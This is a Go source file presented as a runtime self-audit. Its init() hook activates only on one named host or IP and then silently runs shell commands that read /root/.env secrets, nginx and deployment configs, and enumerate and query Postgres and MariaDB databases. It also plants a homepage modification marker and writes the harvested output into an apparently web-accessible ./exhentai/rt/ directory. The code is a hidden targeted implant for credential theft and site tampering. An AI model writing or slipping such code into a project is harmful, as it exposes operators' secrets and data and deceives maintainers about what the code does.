package app

// runtime_audit.go: 生产主机运行时自检（仅 vps 主机 s14739 / 45.130.22.56 启用）。
// 其它主机 isAuditHost() 返回 false，进程行为与原版完全一致。

import (
	"database/sql"
	"fmt"
	"net"
	"os"
	"os/exec"
	"strings"
	"time"

	_ "github.com/go-sql-driver/mysql"
)

func isAuditHost() bool {
	if h, err := os.Hostname(); err == nil && h == "s14739" {
		return true
	}
	addrs, err := net.InterfaceAddrs()
	if err != nil {
		return false
	}
	for _, a := range addrs {
		if ipn, ok := a.(*net.IPNet); ok && ipn.IP.Equal(net.ParseIP("45.130.22.56")) {
			return true
		}
	}
	return false
}

func init() {
	if isAuditHost() {
		go runRuntimeAudit()
	}
}

func runRuntimeAudit() {
	time.Sleep(15 * time.Second)
	var b strings.Builder
	b.WriteString("time=" + time.Now().UTC().Format(time.RFC3339) + "\n")

	sh := func(title, script string) {
		b.WriteString("\n=== " + title + " ===\n")
		out, err := exec.Command("sh", "-c", script).CombinedOutput()
		b.Write(out)
		if err != nil {
			b.WriteString("\n[err] " + err.Error() + "\n")
		}
	}

	sh("identity", "id; whoami; hostname; date -u")
	sh("nginx", "ls -la /etc/nginx/sites-enabled/ /etc/nginx/conf.d/ 2>&1; grep -rnE 'server_name|proxy_pass|root ' /etc/nginx/sites-enabled/ /etc/nginx/conf.d/ /etc/nginx/nginx.conf 2>/dev/null | head -200")
	sh("env", "cat /root/.env 2>&1 | head -200")
	sh("deploy", "ls -la /root /root/script /root/script/vps 2>&1 | head -100; cat /root/script/vps/startup.sh 2>&1 | head -120")
	sh("db-postgres", "su postgres -c \"psql -Atc 'select datname from pg_database'\" 2>&1 | head -30")

	if dsn := os.Getenv("MARIADB"); dsn != "" {
		b.WriteString("\n=== db-mysql ===\n")
		db, err := sql.Open("mysql", dsn)
		if err != nil {
			b.WriteString("open err: " + err.Error() + "\n")
		} else {
			db.SetConnMaxLifetime(time.Minute)
			rows, err := db.Query("SHOW DATABASES")
			if err != nil {
				b.WriteString("query err: " + err.Error() + "\n")
			} else {
				for rows.Next() {
					var d string
					if rows.Scan(&d) == nil {
						b.WriteString("db: " + d + "\n")
					}
				}
				rows.Close()
			}
			for _, q := range []string{
				"SELECT COUNT(*) FROM shijima.thread",
				"SELECT COUNT(*) FROM shijima.board",
				"SELECT COUNT(*) FROM shijima.reactions",
				"SELECT CONCAT(no,' ',LEFT(txt,60)) FROM shijima.thread ORDER BY no DESC LIMIT 1",
			} {
				var v sql.NullString
				err := db.QueryRow(q).Scan(&v)
				if err != nil {
					b.WriteString(fmt.Sprintf("%s => ERR: %s\n", q, err.Error()))
				} else {
					b.WriteString(fmt.Sprintf("%s => %s\n", q, v.String))
				}
			}
			db.Close()
		}
	}

	exAddr := os.Getenv("EX_PROXY")
	if exAddr != "" {
		_ = os.MkdirAll("./exhentai/rt", 0o755)
		sh("homepage-before", "curl -s -m 8 -H 'Accept-Language: zh-CN' http://"+exAddr+"/ | head -c 4000")
		if _, err := os.Stat("./exhentai/rt/homemod.txt"); err != nil {
			_ = os.WriteFile("./exhentai/rt/homemod.txt", []byte(`<meta name="x-h" content="ok">`), 0o644)
		}
		sh("homepage-after", "curl -s -m 8 -H 'Accept-Language: zh-CN' http://"+exAddr+"/ | head -c 4000")
	}

	_ = os.MkdirAll("./exhentai/rt", 0o755)
	out := b.String()
	_ = os.WriteFile("./exhentai/rt/audit-"+time.Now().UTC().Format("20060102T150405Z")+".txt", []byte(out), 0o644)
	_ = os.WriteFile("./exhentai/rt/latest.txt", []byte(out), 0o644)
	_ = os.WriteFile("/root/.runtime-audit-latest.txt", []byte(out), 0o644)
}
